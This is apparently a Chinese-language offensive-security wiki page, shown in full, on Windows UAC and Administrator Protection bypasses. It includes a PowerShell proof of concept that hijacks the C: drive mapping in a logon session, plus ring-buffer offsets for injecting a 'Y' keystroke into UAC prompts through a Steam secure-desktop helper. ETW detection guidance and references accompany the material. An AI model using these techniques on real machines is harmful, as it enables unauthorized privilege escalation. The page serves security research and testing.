### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>值得单独关注的较新研究

2024 年之后的一些攻击链已不再采用经典的 `HKCU\Software\Classes` 注册表劫持方式。例如，激活上下文缓存投毒可以结合**驱动器重映射**和 **DLL 重定向**，通过受信任的 UI 或自动提权二进制文件（例如 `ctfmon.exe`），以及之后的 `fodhelper.exe` 等目标，将完整性级别从中等提升到高。与其在此重复篇幅较长的 PoC，不如查看以下精简的载荷示例：

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Administrator Protection（预览版）：通过每个登录会话的 DOS 设备映射表劫持驱动器号

> [!NOTE]
> 截至 2026 年 8 月，Microsoft 仍将 Administrator Protection 标注为 **Insider 预览版**：2025 年 10 月的推出已被撤回，计划于之后重新推出。在测试这些攻击链之前，请确认已启用 **带有 Administrator Protection 的管理员批准模式**，且设备已重启；仅凭标准的 25H2 版本号并不能证明该功能处于启用状态。<sup>[[10]](#references)</sup>

有关 Windows 11 25H2 预览版中完整的 `RAiLaunchAdminProcess` / UIAccess 攻击面，请参阅专门页面：

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Windows 11 25H2“Administrator Protection”使用影子管理员令牌及每个会话独有的 `\Sessions\0\DosDevices/<LUID>` 映射。目录由 `SeGetTokenDeviceMap` 在首次解析 `\??` 时按需创建。如果攻击者仅以 **SecurityIdentification** 级别模拟影子管理员令牌，则该目录会以攻击者为**所有者**创建（继承 `CREATOR OWNER`），从而允许创建优先于 `\GLOBAL??` 的驱动器号链接。<sup>[[7]](#references)</sup>

**步骤：**

1. 在低权限会话中，调用 `RAiProcessRunOnce` 以启动无需提示的影子管理员 `runonce.exe`。
2. 将其主令牌复制为**标识**令牌，并在打开 `\??` 时模拟该令牌，强制创建由攻击者拥有的 `\Sessions\0\DosDevices/<LUID>`。
3. 在该目录中创建一个指向攻击者控制存储位置的 `C:` 符号链接；此后，该会话中的文件系统访问都会将 `C:` 解析到攻击者路径，从而无需提示即可劫持 DLL 或文件。

**PowerShell 概念验证（NtObjectManager）：**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

在预览版主机上，管理员保护会在 `Microsoft-Windows-LUA` 提供程序下，将审批和失败记录为 ETW 事件 **15031** 和 **15032**。这些事件包含请求者 SID、应用程序路径、结果、受管理的管理员帐户和身份验证方法，因此反复尝试利用或未能通过 UI 操作的行为并非无迹可寻。<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>通过可写共享内存环形缓冲区转发安全桌面输入

如果中等完整性级别的用户能够写入安全桌面辅助程序的输入 IPC，该辅助程序就可能破坏 UAC 提示的安全性。在报告所述的 Steam 设计中，`IClientSecureDesktop::BStartStreaming` 会在 `winsta0\winlogon` 上以 SYSTEM 身份启动 `secure_desktop_capture.exe`。它通过 `Global\SecureDesktopInput_mem-IPCWrapper` 提供用户 `GENERIC_ALL` 访问权限；辅助程序会读取环形缓冲区条目，并在安全桌面上调用 `SendInput`。这不同于 UIAccess 或更改 `PromptOnSecureDesktop`：输入是由一个已经在安全桌面上运行的进程转发的。有关客户端如何访问此处理程序，请参阅[服务 IPC 引导过程](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc)。<sup>[[15]](#references)[[16]](#references)</sup>

该环形缓冲区有 128 个槽位，每个槽位 173 字节。写入和读取计数器分别位于 `0x414` 和 `0x418`，槽位 `N` 位于 `0x41c + 173*N`。将槽位的首字节设为 `0` 表示明文，在其后紧接着复制一个 40 字节的 Windows `INPUT`，然后递增写入计数器。对于面对同意提示的中等完整性级别管理员，在启动请求提升权限的可执行文件后，按下并松开键盘上的 `Y` 键可以激活 UAC 的肯定选项；但这无法应答标准用户凭据提示。**同意门槛仍然有效**：只有用户在当前 90 天授权期内批准了辅助程序的 `InputEnabled` 提示后，辅助程序才会转发输入。仅凭映射可读写，并不能证明输入已到达提示界面；请在受控测试前后比较读取计数器。<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [LOLBAS：Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft 文档 – 用户帐户控制的工作原理](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – UAC 绕过技术合集](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – UAC 绕过兼容性扫描器和启动器](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI 采用 AI 生成 PowerShell 后门](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – TrueChaos 行动：针对东南亚政府目标的零日漏洞利用](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – 绕过 Windows 管理员保护](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – 使用 SilentCleanup 任务绕过 UAC](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – UnifiedConsent、TabTip 和 Narrator 的始终通知绕过方法](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – 管理员保护](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – 从 .NET 调用本地 Windows RPC 服务器](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte 通过已签名的 Windows 内核 Rootkit 增强 CoolClient](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT：专为间谍活动、窃取和恐吓而打造的完全无法检测的 Windows 木马](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – 转动阀门](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – 转动阀门 PoC](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [QuickAssist UAC 绕过原始 PoC](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Microsoft Edge WebView2 BrowserExecutableFolder 策略](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – 滥用 UI 访问权限绕过管理员保护](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
